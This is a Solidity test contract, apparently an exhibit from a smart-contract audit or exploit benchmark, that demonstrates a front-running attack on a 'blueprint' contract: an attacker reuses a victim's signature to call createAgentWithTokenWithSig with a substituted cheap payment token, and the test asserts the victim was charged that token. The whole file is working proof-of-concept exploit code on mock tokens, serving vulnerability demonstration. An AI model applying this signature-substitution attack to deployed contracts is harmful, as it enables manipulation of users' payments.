// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L05_r1 is ExhibitHarness {
    MockERC20 internal cheapToken;
    address internal victim;
    address internal attacker = address(0xBEEF);

    function _setup() private {
        cheapToken = new MockERC20();
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(cheapToken));
        blueprint.setCreateAgentTokenCost(address(cheapToken), 1e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();

        (bytes memory sig, address signer) = generateSignature(projectId, "base64Proposal", "serverURL");
        victim = signer;

        mockToken.mint(victim, 1000e18);
        cheapToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        cheapToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(cheapToken));

        uint256 beforeBal = cheapToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, "base64Proposal", address(0), "serverURL", address(cheapToken), sig
        );

        uint256 afterBal = cheapToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1e18, "victim charged substituted dust token");
    }
}
